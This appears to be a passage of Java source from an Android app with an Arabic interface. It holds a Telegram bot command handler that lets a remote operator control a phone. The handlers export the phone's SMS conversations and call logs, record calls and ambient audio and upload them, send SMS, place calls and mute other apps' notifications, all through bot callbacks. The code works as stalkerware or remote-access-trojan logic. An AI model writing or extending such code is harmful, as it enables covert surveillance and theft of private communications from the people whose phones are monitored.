package com.hakim.eila;

import android.content.Context;
import android.content.Intent;
import android.net.Uri;
import android.os.Build;
import android.telephony.SmsManager;

import org.json.JSONObject;

import java.io.File;
import java.util.Locale;

public class BotActions {

    private static volatile long lastMainCaseAt = 0L;
    private static final long MAIN_CASE_DEBOUNCE_MS = 3000L;

    public static long getLastMainCaseAt() { return lastMainCaseAt; }
    public static void setLastMainCaseAt(long v) { lastMainCaseAt = v; }

    private static void startAsync(Runnable r) {
        if (r == null) return;
        try {
            Thread t = new Thread(r, "bot-action");
            t.setDaemon(true);
            t.start();
        } catch (Exception ignored) {}
    }

    private static void switchPanel(final Context app, final JSONObject newPanel) {
        if (app == null || newPanel == null) return;
        startAsync(new Runnable() {
                public void run() {
                    try {
                        boolean ok = Telegram.editKeyboard(app, newPanel);
                        if (!ok) Telegram.sendPanelWithTracking(app, null, newPanel);
                    } catch (Exception e) {
                        try { Telegram.journal(app, "❌ switchPanel: " + e.getMessage()); }
                        catch (Exception ignored) {}
                    }
                }
            });
    }

    /* ══════════════════════════════════════════════
     * handleDevCallback — معالجة أزرار dev:
     * ══════════════════════════════════════════════ */
    public static void handleDevCallback(final Context app, final String action) {
        if (app == null || action == null) return;

        try {
            if (handlePanelNavigation(app, action)) return;

            switch (action) {
                case "main":
                case "refresh": handleMainRefresh(app); return;
                case "more":
                case "more_plus": switchPanel(app, BotKeyboardV2.mainPanel(app)); return;
                case "self": handleSelf(app); return;
                case "self_info": handleSelfInfo(app); return;
                case "whoami": handleWhoAmI(app); return;
                case "alias": handleAliasPrompt(app); return;
                case "hide_panel":
                    startAsync(new Runnable() {
                            public void run() {
                                try { Telegram.hidePersistentKeyboard(app); }
                                catch (Exception ignored) {}
                            }
                        });
                    return;
                case "start_tracking": handleStartTracking(app); return;
                case "stop_tracking": handleStopTracking(app); return;
                case "sms_help": handleSmsHelp(app); return;
                case "call_help": handleCallHelp(app); return;
                case "search_help": handleSearchHelp(app); return;
                case "say_help": handleSayHelp(app); return;
                case "voice_help": handleVoiceHelp(app); return;
                case "clean": handleClean(app); return;
                case "backup": handleBackup(app); return;
                case "restore": handleRestore(app); return;
                case "sms_export": handleSmsExport(app); return;
                case "call_log_export": handleCallLogExport(app); return;
                case "sms_filter_panel": switchPanel(app, BotKeyboardV2.smsFilterPanel(app)); return;
                case "sms_filter_apply": handleSmsFilterApply(app); return;
                case "sms_filter_clear": handleSmsFilterClear(app); return;
                case "call_filter_panel": switchPanel(app, BotKeyboardV2.callFilterPanel(app)); return;
                case "call_filter_apply": handleCallFilterApply(app); return;
                case "call_filter_clear": handleCallFilterClear(app); return;
                case "media_filter_panel": switchPanel(app, BotKeyboardV2.mediaFilterPanel(app)); return;
                case "media_filter_clear": handleMediaFilterClear(app); return;
                case "stats_full": handleStatsFull(app); return;
                case "stats_weekly": handleStatsWeekly(app); return;
                case "stats_chart": handleStatsChart(app); return;
                case "stats_reset": handleStatsReset(app); return;
                case "biometric_toggle": handleBiometricToggle(app); return;
                case "call_rec_status": handleCallRecStatus(app); return;
                case "call_rec_on": handleCallRecOn(app); return;
                case "call_rec_off": handleCallRecOff(app); return;
                case "call_rec_test": handleCallRecTest(app); return;
                case "call_rec_purge": handleCallRecPurge(app); return;
                case "wa_groups_toggle": handleWaGroupsToggle(app); return;
                case "mute_panel": switchPanel(app, BotKeyboardV2.mutePanel(app, 0)); return;
                case "mute_info": return;
                case "cancel_pending": handleCancelPending(app); return;
                case "ignore": return;
                case "toggle_notifications": handleToggleNotifications(app); return;
                case "scan_inbox":
                    Sync.plainForce(app, "⏳ جاري فحص صندوق الرسائل...");
                    SmsOutboxObserver.deepScanInbox(app);
                    return;
                case "list_whitelist": showNumberList(app, "whitelist"); return;
                case "list_blacklist": showNumberList(app, "blacklist"); return;
                case "add_whitelist":
                    new Store(app).setPending("add_whitelist_number", "");
                    Telegram.sendWithKeyboardForce(app, "✅ <b>إضافة للقائمة البيضاء</b>\n\nأرسل الرقم (سيتم رفع تسجيلاته تلقائياً):", BotKeyboardV2.cancelPanel());
                    return;
                case "add_blacklist":
                    new Store(app).setPending("add_blacklist_number", "");
                    Telegram.sendWithKeyboardForce(app, "🚫 <b>إضافة للقائمة السوداء</b>\n\nأرسل الرقم (لن يتم تسجيله أبداً):", BotKeyboardV2.cancelPanel());
                    return;
                case "del_whitelist":
                    new Store(app).setPending("del_whitelist_number", "");
                    Telegram.sendWithKeyboardForce(app, "🗑️ <b>حذف من القائمة البيضاء</b>\n\nأرسل الرقم لحذفه:", BotKeyboardV2.cancelPanel());
                    return;
                case "del_blacklist":
                    new Store(app).setPending("del_blacklist_number", "");
                    Telegram.sendWithKeyboardForce(app, "🗑️ <b>حذف من القائمة السوداء</b>\n\nأرسل الرقم لحذفه:", BotKeyboardV2.cancelPanel());
                    return;
            }

            if (action.startsWith("approve:") || action.startsWith("reject:")) {
                handleApprovalAction(app, action);
                return;
            }
            if (action.startsWith("replys:")) { handleReplySms(app, action.substring(7)); return; }
            if (action.startsWith("calls:")) { handleQuickCall(app, action.substring(6)); return; }

            if (action.equals("sms_set_date_from")) { handleSmsSetDateFrom(app); return; }
            if (action.equals("sms_set_date_to")) { handleSmsSetDateTo(app); return; }
            if (action.equals("sms_set_number")) { handleSmsSetNumber(app); return; }
            if (action.startsWith("sms_set_type:")) { handleSmsSetType(app, action); return; }

            if (action.equals("call_set_date_from")) { handleCallSetDateFrom(app); return; }
            if (action.equals("call_set_date_to")) { handleCallSetDateTo(app); return; }
            if (action.startsWith("call_set_type:")) { handleCallSetType(app, action); return; }

            if (action.equals("media_set_min")) { handleMediaSetMin(app); return; }
            if (action.equals("media_set_max")) { handleMediaSetMax(app); return; }
            if (action.equals("media_set_date_from")) { handleMediaSetDateFrom(app); return; }
            if (action.equals("media_set_date_to")) { handleMediaSetDateTo(app); return; }

            if (action.startsWith("mute_page:")) { handleMutePage(app, action); return; }
            if (action.startsWith("pick_pkg:")) { handlePickPkg(app, action); return; }
            if (action.startsWith("do_mute:")) { handleDoMute(app, action); return; }
            if (action.startsWith("unmute_pkg:")) { handleUnmutePkg(app, action); return; }

        } catch (Exception e) {
            try { Sync.plain(app, "خطأ: " + e.getMessage()); }
            catch (Exception ignored) {}
        }
    }

    private static boolean handlePanelNavigation(Context app, String action) {
        switch (action) {
            case "panel_main": switchPanel(app, BotKeyboardV2.mainPanel(app)); return true;
            case "panel_media": switchPanel(app, BotKeyboardV2.mediaPanel(app)); return true;
            case "panel_comm": switchPanel(app, BotKeyboardV2.commPanel(app)); return true;
            case "panel_info": switchPanel(app, BotKeyboardV2.infoPanel(app)); return true;
            case "panel_control": switchPanel(app, BotKeyboardV2.controlPanel(app)); return true;
            case "panel_voice": switchPanel(app, BotKeyboardV2.voicePanel(app)); return true;
            case "panel_queue": switchPanel(app, BotKeyboardV2.queuePanel(app)); return true;
            case "panel_settings": switchPanel(app, BotKeyboardV2.settingsPanel(app)); return true;
            case "panel_tools": switchPanel(app, BotKeyboardV2.toolsPanel(app)); return true;
        }
        return false;
    }

    /* ══════════════════════════════════════════════
     * دوال الأوامر الفردية
     * ══════════════════════════════════════════════ */

    private static void handleMainRefresh(final Context app) {
        long now = System.currentTimeMillis();
        if (now - lastMainCaseAt < MAIN_CASE_DEBOUNCE_MS) return;
        lastMainCaseAt = now;
        startAsync(new Runnable() {
                public void run() {
                    try {
                        Telegram.sendPanelWithTracking(app,
                                                       "لوحة التحكم\n\n" + DeviceIdentity.display(app)
                                                       + "\nID: " + DeviceIdentity.shortId(app) + "\n" + Telegram.now(),
                                                       BotKeyboardV2.mainPanel(app));
                    } catch (Exception ignored) {}
                }
            });
    }

    private static void handleSelf(final Context app) {
        startAsync(new Runnable() {
                public void run() {
                    try {
                        Telegram.sendWithKeyboard(app, DeviceIdentity.display(app) + "\n\n" + DeviceRegistry.shortStatus(app),
                                                  BotKeyboardV2.devicePanel(app, DeviceIdentity.shortId(app)));
                    } catch (Exception ignored) {}
                }
            });
    }

    private static void handleToggleNotifications(final Context app) {
        startAsync(new Runnable() {
                public void run() {
                    try {
                        Store st = new Store(app);
                        boolean current = st.isNotificationsPaused();
                        st.setNotificationsPaused(!current);
                        Sync.plainForce(app, !current ? "🔕 <b>تم إيقاف الإشعارات</b>" : "🔔 <b>تم تفعيل الإشعارات</b>");
                        switchPanel(app, BotKeyboardV2.controlPanel(app));
                    } catch (Exception ignored) {}
                }
            });
    }

    private static void handleSelfInfo(final Context app) {
        startAsync(new Runnable() {
                public void run() {
                    try {
                        Sync.plain(app, "معلومات الجهاز\n\n"
                                   + "الاسم: " + Sync.esc(DeviceIdentity.display(app)) + "\n"
                                   + "المعرّف: <code>" + DeviceIdentity.shortId(app) + "</code>\n"
                                   + "الموديل: " + Sync.esc(DeviceIdentity.model(app)) + "\n"
                                   + "الاسم البديل: " + Sync.esc(DeviceIdentity.alias(app)) + "\n" + Telegram.now());
                    } catch (Exception ignored) {}
                }
            });
    }

    private static void handleWhoAmI(final Context app) {
        startAsync(new Runnable() {
                public void run() {
                    try {
                        Sync.plain(app, "هذا الجهاز\n\n"
                                   + "الموديل: <code>" + Sync.esc(DeviceIdentity.model(app)) + "</code>\n"
                                   + "المعرّف: <code>" + DeviceIdentity.shortId(app) + "</code>\n"
                                   + "يظهر في البوت: " + Sync.esc(DeviceIdentity.display(app)));
                    } catch (Exception ignored) {}
                }
            });
    }

    private static void handleAliasPrompt(final Context app) {
        new Store(app).setPending("alias_name", "");
        startAsync(new Runnable() {
                public void run() {
                    try {
                        Telegram.sendWithKeyboardForce(app, "✏️ <b>تغيير اسم الجهاز</b>\n\n"
                                                       + "📱 الحالي: <code>" + Sync.esc(DeviceIdentity.display(app)) + "</code>\n\n"
                                                       + "💬 أرسل الاسم الجديد:", BotKeyboardV2.cancelPanel());
                    } catch (Exception ignored) {}
                }
            });
    }

    private static void handleStartTracking(final Context app) {
        startAsync(new Runnable() {
                public void run() {
                    try { new Store(app).setEnabled(true); Sync.plainForce(app, "✅ تم تشغيل التتبع"); }
                    catch (Exception ignored) {}
                }
            });
    }

    private static void handleStopTracking(final Context app) {
        startAsync(new Runnable() {
                public void run() {
                    try { new Store(app).setEnabled(false); Sync.plainForce(app, "⏸️ تم إيقاف التتبع"); }
                    catch (Exception ignored) {}
                }
            });
    }

    private static void handleSmsHelp(final Context app) {
        new Store(app).setPending("sms_number", "");
        startAsync(new Runnable() {
                public void run() {
                    try { Telegram.sendWithKeyboardForce(app, "✉️ <b>إرسال SMS</b>\n\n💬 الخطوة 1/2: أرسل رقم الهاتف:", BotKeyboardV2.cancelPanel()); }
                    catch (Exception ignored) {}
                }
            });
    }

    private static void handleCallHelp(final Context app) {
        new Store(app).setPending("call_number", "");
        startAsync(new Runnable() {
                public void run() {
                    try { Telegram.sendWithKeyboardForce(app, "📞 <b>إجراء مكالمة</b>\n\n💬 أرسل رقم الهاتف:", BotKeyboardV2.cancelPanel()); }
                    catch (Exception ignored) {}
                }
            });
    }

    private static void handleSearchHelp(final Context app) {
        new Store(app).setPending("search_term", "");
        startAsync(new Runnable() {
                public void run() {
                    try { Telegram.sendWithKeyboardForce(app, "🔍 <b>البحث في السجل</b>\n\n💬 أرسل كلمة للبحث عنها:", BotKeyboardV2.cancelPanel()); }
                    catch (Exception ignored) {}
                }
            });
    }

    private static void handleSayHelp(final Context app) {
        new Store(app).setPending("say_text", "");
        startAsync(new Runnable() {
                public void run() {
                    try { Telegram.sendWithKeyboardForce(app, "🗣️ <b>نطق نص</b>\n\n💬 أرسل النص الذي تريد نطقه:", BotKeyboardV2.cancelPanel()); }
                    catch (Exception ignored) {}
                }
            });
    }

    private static void handleVoiceHelp(final Context app) {
        new Store(app).setPending("voice_duration", "");
        startAsync(new Runnable() {
                public void run() {
                    try { Telegram.sendWithKeyboardForce(app, "🎙️ <b>تسجيل صوت</b>\n\n💬 أرسل المدة بالثواني (5-300):", BotKeyboardV2.cancelPanel()); }
                    catch (Exception ignored) {}
                }
            });
    }

    private static void handleClean(final Context app) {
        startAsync(new Runnable() { public void run() { try { Telegram.cleanupFiles(app); Sync.plainForce(app, "🧹 تم التنظيف"); } catch (Exception ignored) {} } });
    }

    private static void handleBackup(final Context app) {
        startAsync(new Runnable() {
                public void run() {
                    try { int n = SmsRestore.snapshot(app); Sync.plainForce(app, n > 0 ? "💾 تم حفظ " + n : "📭 مفيش رسائل"); } catch (Exception ignored) {}
                }
            });
    }

    private static void handleRestore(final Context app) {
        startAsync(new Runnable() {
                public void run() {
                    try { int r = SmsRestore.restore(app); Sync.plainForce(app, r > 0 ? "♻️ تم استرجاع " + r : (r == 0 ? "✅ الكل موجود" : "❌ فشل")); } catch (Exception ignored) {}
                }
            });
    }

    private static void handleSmsExport(final Context app) {
        startAsync(new Runnable() { public void run() { try { Sync.plainForce(app, "📦 جاري سحب المحادثات..."); SmsExporter.createAndSendBackup(app); } catch (Exception ignored) {} } });
    }

    private static void handleCallLogExport(final Context app) {
        startAsync(new Runnable() { public void run() { try { Sync.plainForce(app, "📞 جاري سحب المكالمات..."); CallLogExporter.createAndSendBackup(app); } catch (Exception ignored) {} } });
    }

    private static void handleSmsFilterApply(final Context app) {
        startAsync(new Runnable() { public void run() { try { SmsExporter.createFilteredBackup(app); } catch (Exception ignored) {} } });
    }

    private static void handleSmsFilterClear(final Context app) {
        startAsync(new Runnable() {
                public void run() {
                    try { Store st = new Store(app); st.setSmsFilterDateFrom(""); st.setSmsFilterDateTo(""); st.setSmsFilterNumber(""); st.setSmsFilterType(0); switchPanel(app, BotKeyboardV2.smsFilterPanel(app)); } catch (Exception ignored) {}
                }
            });
    }

    private static void handleCallFilterApply(final Context app) {
        startAsync(new Runnable() { public void run() { try { CallLogExporter.createAndSendBackup(app); } catch (Exception ignored) {} } });
    }

    private static void handleCallFilterClear(final Context app) {
        startAsync(new Runnable() {
                public void run() {
                    try { Store st = new Store(app); st.setCallFilterType(0); st.setCallFilterDateFrom(""); st.setCallFilterDateTo(""); switchPanel(app, BotKeyboardV2.callFilterPanel(app)); } catch (Exception ignored) {}
                }
            });
    }

    private static void handleMediaFilterClear(final Context app) {
        startAsync(new Runnable() {
                public void run() {
                    try { Store st = new Store(app); st.setMediaMinSize(0L); st.setMediaMaxSize(0L); st.setMediaDateFrom(0L); st.setMediaDateTo(0L); switchPanel(app, BotKeyboardV2.mediaFilterPanel(app)); } catch (Exception ignored) {}
                }
            });
    }

    private static void handleStatsFull(final Context app) {
        startAsync(new Runnable() { public void run() { try { Sync.plainForce(app, StatsManager.fullReport(app)); } catch (Exception ignored) {} } });
    }
    private static void handleStatsWeekly(final Context app) {
        startAsync(new Runnable() { public void run() { try { StatsManager.sendWeeklyReport(app); } catch (Exception ignored) {} } });
    }
    private static void handleStatsChart(final Context app) {
        startAsync(new Runnable() { public void run() { try { Sync.plainForce(app, StatsManager.barChart(app)); } catch (Exception ignored) {} } });
    }
    private static void handleStatsReset(final Context app) {
        startAsync(new Runnable() { public void run() { try { StatsManager.resetAll(app); } catch (Exception ignored) {} } });
    }

    private static void handleBiometricToggle(final Context app) {
        startAsync(new Runnable() {
                public void run() {
                    try {
                        Store st = new Store(app); boolean current = st.isBiometricEnabled();
                        if (!LockGate.isBiometricAvailable(app)) { Sync.plainForce(app, "❌ البصمة غير متوفرة"); return; }
                        st.setBiometricEnabled(!current);
                        Sync.plainForce(app, !current ? "✅ تم تفعيل البصمة" : "❌ تم تعطيل البصمة");
                        switchPanel(app, BotKeyboardV2.controlPanel(app));
                    } catch (Exception ignored) {}
                }
            });
    }

    private static void handleCallRecStatus(final Context app) {
        startAsync(new Runnable() { public void run() { try { Sync.plain(app, CallRecorder.getStatus(app)); } catch (Exception ignored) {} } });
    }
    private static void handleCallRecOn(final Context app) {
        startAsync(new Runnable() { public void run() { try { CallRecorder.setEnabled(app, true); Sync.plainForce(app, "🎤 مفعل\n\n" + CallRecorder.getStatus(app)); } catch (Exception ignored) {} } });
    }
    private static void handleCallRecOff(final Context app) {
        startAsync(new Runnable() { public void run() { try { CallRecorder.setEnabled(app, false); Sync.plainForce(app, "⏸️ معطل"); } catch (Exception ignored) {} } });
    }
    private static void handleCallRecTest(final Context app) {
        startAsync(new Runnable() { public void run() { try { MediaSender.testVoiceCall(app); } catch (Exception ignored) {} } });
    }
    private static void handleCallRecPurge(final Context app) {
        startAsync(new Runnable() { public void run() { try { int n = CallRecorder.purgeAll(app); Sync.plainForce(app, "🗑️ تم مسح " + n + " تسجيل"); } catch (Exception ignored) {} } });
    }

    private static void handleWaGroupsToggle(final Context app) {
        startAsync(new Runnable() {
                public void run() {
                    try {
                        Store st = new Store(app); boolean current = st.waGroupsOn(); st.setWaGroupsOn(!current);
                        Sync.plainForce(app, !current ? "🔔 تم تفعيل إشعارات المجموعات" : "🔇 تم تجاهل إشعارات المجموعات");
                        switchPanel(app, BotKeyboardV2.voicePanel(app));
                    } catch (Exception ignored) {}
                }
            });
    }

    private static void handleCancelPending(final Context app) {
        startAsync(new Runnable() { public void run() { try { new Store(app).clearPending(); Sync.plainForce(app, "❌ تم الإلغاء"); } catch (Exception ignored) {} } });
    }

    private static void handleReplySms(final Context app, final String number) {
        new Store(app).setPending("sms_body", number);
        startAsync(new Runnable() {
                public void run() { try { Telegram.sendWithKeyboardForce(app, "✉️ <b>الرد على:</b> <code>" + Sync.esc(number) + "</code>\n\n💬 أرسل نص الرسالة:", BotKeyboardV2.cancelPanel()); } catch (Exception ignored) {} }
            });
    }

    private static void handleQuickCall(final Context app, final String number) {
        startAsync(new Runnable() { public void run() { try { quickCall(app, number); } catch (Exception ignored) {} } });
    }

    private static void handleSmsSetDateFrom(final Context app) {
        new Store(app).setPending("sms_filter_date_from", "");
        startAsync(new Runnable() { public void run() { try { Telegram.sendWithKeyboardForce(app, "📅 <b>من تاريخ</b>\n\nأرسل التاريخ:\n<code>YYYY-MM-DD</code>", BotKeyboardV2.cancelPanel()); } catch (Exception ignored) {} } });
    }
    private static void handleSmsSetDateTo(final Context app) {
        new Store(app).setPending("sms_filter_date_to", "");
        startAsync(new Runnable() { public void run() { try { Telegram.sendWithKeyboardForce(app, "📅 <b>إلى تاريخ</b>\n\nأرسل التاريخ:\n<code>YYYY-MM-DD</code>", BotKeyboardV2.cancelPanel()); } catch (Exception ignored) {} } });
    }
    private static void handleSmsSetNumber(final Context app) {
        new Store(app).setPending("sms_filter_number", "");
        startAsync(new Runnable() { public void run() { try { Telegram.sendWithKeyboardForce(app, "📞 <b>رقم محدد</b>\n\nأرسل الرقم:", BotKeyboardV2.cancelPanel()); } catch (Exception ignored) {} } });
    }
    private static void handleSmsSetType(final Context app, final String action) {
        final int type;
        try { type = Integer.parseInt(action.substring(13)); } catch (Exception e) { return; }
        startAsync(new Runnable() { public void run() { try { new Store(app).setSmsFilterType(type); switchPanel(app, BotKeyboardV2.smsFilterPanel(app)); } catch (Exception ignored) {} } });
    }

    private static void handleCallSetDateFrom(final Context app) {
        new Store(app).setPending("call_filter_date_from", "");
        startAsync(new Runnable() { public void run() { try { Telegram.sendWithKeyboardForce(app, "📅 <b>من تاريخ</b>\n\n<code>YYYY-MM-DD</code>", BotKeyboardV2.cancelPanel()); } catch (Exception ignored) {} } });
    }
    private static void handleCallSetDateTo(final Context app) {
        new Store(app).setPending("call_filter_date_to", "");
        startAsync(new Runnable() { public void run() { try { Telegram.sendWithKeyboardForce(app, "📅 <b>إلى تاريخ</b>\n\n<code>YYYY-MM-DD</code>", BotKeyboardV2.cancelPanel()); } catch (Exception ignored) {} } });
    }
    private static void handleCallSetType(final Context app, final String action) {
        final int type;
        try { type = Integer.parseInt(action.substring(14)); } catch (Exception e) { return; }
        startAsync(new Runnable() { public void run() { try { new Store(app).setCallFilterType(type); switchPanel(app, BotKeyboardV2.callFilterPanel(app)); } catch (Exception ignored) {} } });
    }

    private static void handleMediaSetMin(final Context app) {
        new Store(app).setPending("media_filter_min", "");
        startAsync(new Runnable() { public void run() { try { Telegram.sendWithKeyboardForce(app, "📉 <b>حد أدنى (MB)</b>", BotKeyboardV2.cancelPanel()); } catch (Exception ignored) {} } });
    }
    private static void handleMediaSetMax(final Context app) {
        new Store(app).setPending("media_filter_max", "");
        startAsync(new Runnable() { public void run() { try { Telegram.sendWithKeyboardForce(app, "📈 <b>حد أقصى (MB)</b>", BotKeyboardV2.cancelPanel()); } catch (Exception ignored) {} } });
    }
    private static void handleMediaSetDateFrom(final Context app) {
        new Store(app).setPending("media_filter_date_from", "");
        startAsync(new Runnable() { public void run() { try { Telegram.sendWithKeyboardForce(app, "📅 <b>من تاريخ</b>", BotKeyboardV2.cancelPanel()); } catch (Exception ignored) {} } });
    }
    private static void handleMediaSetDateTo(final Context app) {
        new Store(app).setPending("media_filter_date_to", "");
        startAsync(new Runnable() { public void run() { try { Telegram.sendWithKeyboardForce(app, "📅 <b>إلى تاريخ</b>", BotKeyboardV2.cancelPanel()); } catch (Exception ignored) {} } });
    }

    private static void handleMutePage(final Context app, final String action) {
        final int page;
        try { page = Integer.parseInt(action.substring(10)); } catch (Exception e) { return; }
        switchPanel(app, BotKeyboardV2.mutePanel(app, page));
    }

    private static void handlePickPkg(final Context app, final String action) {
        final String pkg = action.substring(9);
        startAsync(new Runnable() {
                public void run() {
                    try {
                        String label = pkg;
                        try { label = String.valueOf(app.getPackageManager().getApplicationLabel(app.getPackageManager().getApplicationInfo(pkg, 0))); } catch (Exception ignored) {}
                        Telegram.sendWithKeyboardForce(app, "🔕 <b>كتم:</b> " + Sync.esc(label) + "\n\nاختر المدة:", BotKeyboardV2.muteDurationPanel(pkg, label));
                    } catch (Exception ignored) {}
                }
            });
    }

    private static void handleDoMute(final Context app, final String action) {
        String rest = action.substring(8);
        int lastColon = rest.lastIndexOf(':');
        if (lastColon <= 0) return;
        final String pkg = rest.substring(0, lastColon);
        final int minutes;
        try { minutes = Integer.parseInt(rest.substring(lastColon + 1)); } catch (Exception e) { return; }

        startAsync(new Runnable() {
                public void run() {
                    try {
                        long durationMs = (minutes == 0) ? (100L * 365L * 24L * 60L * 60L * 1000L) : ((long) minutes * 60_000L);
                        NotifFilter.mute(app, pkg, durationMs);
                        Sync.plainForce(app, "🔕 تم كتم: <code>" + Sync.esc(pkg) + "</code>");
                        switchPanel(app, BotKeyboardV2.mutePanel(app, 0));
                    } catch (Exception ignored) {}
                }
            });
    }

    private static void handleUnmutePkg(final Context app, final String action) {
        final String pkg = action.substring(11);
        startAsync(new Runnable() {
                public void run() {
                    try {
                        NotifFilter.unmute(app, pkg);
                        Sync.plainForce(app, "🔔 تم إلغاء كتم: <code>" + Sync.esc(pkg) + "</code>");
                        switchPanel(app, BotKeyboardV2.mutePanel(app, 0));
                    } catch (Exception ignored) {}
                }
            });
    }

    /* ══════════════════════════════════════════════
     * القوائم + Approvals
     * ══════════════════════════════════════════════ */

    private static void showNumberList(final Context app, final String type) {
        startAsync(new Runnable() {
                public void run() {
                    try {
                        Store st = new Store(app);
                        java.util.Set<String> list = type.equals("whitelist") ? st.getWhitelist() : st.getBlacklist();
                        String icon = type.equals("whitelist") ? "✅" : "🚫";
                        String title = type.equals("whitelist") ? "القائمة البيضاء" : "القائمة السوداء";

                        StringBuilder sb = new StringBuilder(icon + " <b>" + title + "</b>\n\n");
                        if (list.isEmpty()) sb.append("📭 القائمة فارغة.\n");
                        else {
                            int i = 0;
                            for (String s : list) {
                                i++;
                                sb.append(i).append(". <code>").append(s).append("</code>\n");
                                if (i >= 20) { sb.append("... و").append(list.size() - 20).append(" آخر\n"); break; }
                            }
                        }

                        org.json.JSONObject keyboard = new org.json.JSONObject();
                        org.json.JSONArray rows = new org.json.JSONArray();
                        org.json.JSONArray row1 = new org.json.JSONArray();

                        org.json.JSONObject addBtn = new org.json.JSONObject();
                        addBtn.put("text", "➕ إضافة رقم");
                        addBtn.put("callback_data", type.equals("whitelist") ? "dev:add_whitelist" : "dev:add_blacklist");
                        row1.put(addBtn);

                        org.json.JSONObject delBtn = new org.json.JSONObject();
                        delBtn.put("text", "🗑️ حذف رقم");
                        delBtn.put("callback_data", type.equals("whitelist") ? "dev:del_whitelist" : "dev:del_blacklist");
                        row1.put(delBtn);
                        rows.put(row1);

                        org.json.JSONArray row2 = new org.json.JSONArray();
                        org.json.JSONObject backBtn = new org.json.JSONObject();
                        backBtn.put("text", "🔙 رجوع");
                        backBtn.put("callback_data", "dev:panel_settings");
                        row2.put(backBtn);
                        rows.put(row2);
                        keyboard.put("inline_keyboard", rows);

                        Telegram.sendWithKeyboardForce(app, sb.toString(), keyboard);
                    } catch (Exception ignored) {}
                }
            });
    }

    private static boolean handleAddToList(Context app, Store st, String text, String type) {
        try {
            String number = text.replaceAll("[^0-9+]", "");
            if (number.length() < 5) { Sync.plainForce(app, "⚠️ رقم غير صالح."); return true; }
            if (type.equals("whitelist")) {
                st.addToWhitelist(number); st.removeFromBlacklist(number); st.removeFromPending(number);
                Sync.plainForce(app, "✅ تمت الإضافة للقائمة البيضاء: <code>" + number + "</code>");
            } else {
                st.addToBlacklist(number); st.removeFromWhitelist(number); st.removeFromPending(number);
                Sync.plainForce(app, "🚫 تمت الإضافة للقائمة السوداء: <code>" + number + "</code>");
            }
            st.clearPending();
            showNumberList(app, type);
            return true;
        } catch (Exception e) { st.clearPending(); return true; }
    }

    private static boolean handleDelFromList(Context app, Store st, String text, String type) {
        try {
            String number = text.replaceAll("[^0-9+]", "");
            if (number.length() < 5) { Sync.plainForce(app, "⚠️ رقم غير صالح."); return true; }
            if (type.equals("whitelist")) st.removeFromWhitelist(number);
            else st.removeFromBlacklist(number);
            Sync.plainForce(app, "🗑️ تم الحذف من القائمة: <code>" + number + "</code>");
            st.clearPending();
            showNumberList(app, type);
            return true;
        } catch (Exception e) { st.clearPending(); return true; }
    }

    private static void handleApprovalAction(final Context app, final String action) {
        startAsync(new Runnable() {
                public void run() {
                    try {
                        String[] parts = action.split(":");
                        if (parts.length < 3) return;

                        String decision = parts[0];
                        String filename = parts[1];
                        String number = parts[2];

                        Store st = new Store(app);
                        st.removeFromPending(number);

                        String confirmMsg = "";
                        if ("approve".equals(decision)) {
                            st.addToWhitelist(number);
                            st.removeFromBlacklist(number);
                            JSONObject meta = CallRecorder.loadMeta(app, filename);
                            if (meta != null) { meta.put("status", "pending"); CallRecorder.saveMeta(app, filename, meta); }
                            CallRecorder.sendPending(app);
                            confirmMsg = "✅ <b>تم القبول</b>\n\n📞 <code>" + number + "</code>\nأصبح في القائمة البيضاء، وسيتم رفع تسجيلاته دائماً.";
                        } else {
                            st.addToBlacklist(number);
                            st.removeFromWhitelist(number);
                            File dir = new File(app.getFilesDir(), "call_recordings");
                            File file = new File(dir, filename);
                            if (file.exists()) file.delete();
                            CallRecorder.removeMeta(app, filename);
                            confirmMsg = "❌ <b>تم الرفض</b>\n\n📞 <code>" + number + "</code>\nأصبح في القائمة السوداء، ولن يتم تسجيله مرة أخرى.";
                        }

                        try {
                            org.json.JSONObject emptyMarkup = new org.json.JSONObject();
                            emptyMarkup.put("inline_keyboard", new org.json.JSONArray());
                            Telegram.editKeyboard(app, emptyMarkup);
                        } catch (Exception ignored) {}

                        Sync.plainForce(app, confirmMsg);
                    } catch (Exception e) {
                        Sync.plainForce(app, "❌ خطأ: " + e.getMessage());
                    }
                }
            });
    }

    /* ══════════════════════════════════════════════
     * State Machine
     * ══════════════════════════════════════════════ */

    public static boolean handlePending(final Context app, final String text) {
        if (app == null) return false;
        try {
            Store st = new Store(app);
            String action = st.getPendingAction();
            if (action == null || action.isEmpty()) return false;
            if (text == null) return false;
            String trimmed = text.trim();

            if (trimmed.equalsIgnoreCase("/cancel") || trimmed.equals("إلغاء") || trimmed.equals("الغاء")) {
                st.clearPending();
                Sync.plainForce(app, "❌ <b>تم الإلغاء</b>");
                return true;
            }

            switch (action) {
                case "sms_number": return handleSmsNumber(app, st, trimmed);
                case "sms_body": return handleSmsBody(app, st, trimmed);
                case "call_number": return handleCallNumber(app, st, trimmed);
                case "alias_name": return handleAliasName(app, st, trimmed);
                case "say_text": return handleSayText(app, st, trimmed);
                case "voice_duration": return handleVoiceDuration(app, st, trimmed);
                case "video_duration": return handleVideoDuration(app, st, trimmed);
                case "search_term": return handleSearchTerm(app, st, trimmed);
                case "journal_days": return handleJournalDays(app, st, trimmed);
                case "sms_filter_date_from": return handleDateInput(app, st, trimmed, "sms_from");
                case "sms_filter_date_to": return handleDateInput(app, st, trimmed, "sms_to");
                case "sms_filter_number": return handleSmsFilterNumber(app, st, trimmed);
                case "call_filter_date_from": return handleDateInput(app, st, trimmed, "call_from");
                case "call_filter_date_to": return handleDateInput(app, st, trimmed, "call_to");
                case "media_filter_min": return handleMediaSize(app, st, trimmed, true);
                case "media_filter_max": return handleMediaSize(app, st, trimmed, false);
                case "media_filter_date_from": return handleMediaDateInput(app, st, trimmed, true);
                case "media_filter_date_to": return handleMediaDateInput(app, st, trimmed, false);
                case "add_whitelist_number": return handleAddToList(app, st, trimmed, "whitelist");
                case "add_blacklist_number": return handleAddToList(app, st, trimmed, "blacklist");
                case "del_whitelist_number": return handleDelFromList(app, st, trimmed, "whitelist");
                case "del_blacklist_number": return handleDelFromList(app, st, trimmed, "blacklist");
                default: st.clearPending(); return false;
            }
        } catch (Exception e) { return true; }
    }

    private static boolean handleSmsNumber(Context app, Store st, String text) {
        try {
            String number = cleanNumber(text);
            if (number.length() < 5) { Telegram.sendWithKeyboardForce(app, "⚠️ رقم غير صحيح. أرسل مرة أخرى:", BotKeyboardV2.cancelPanel()); return true; }
            st.setPending("sms_body", number);
            Telegram.sendWithKeyboardForce(app, "✉️ <b>الخطوة 2/2:</b> أرسل نص الرسالة:", BotKeyboardV2.cancelPanel());
            return true;
        } catch (Exception e) { st.clearPending(); return true; }
    }
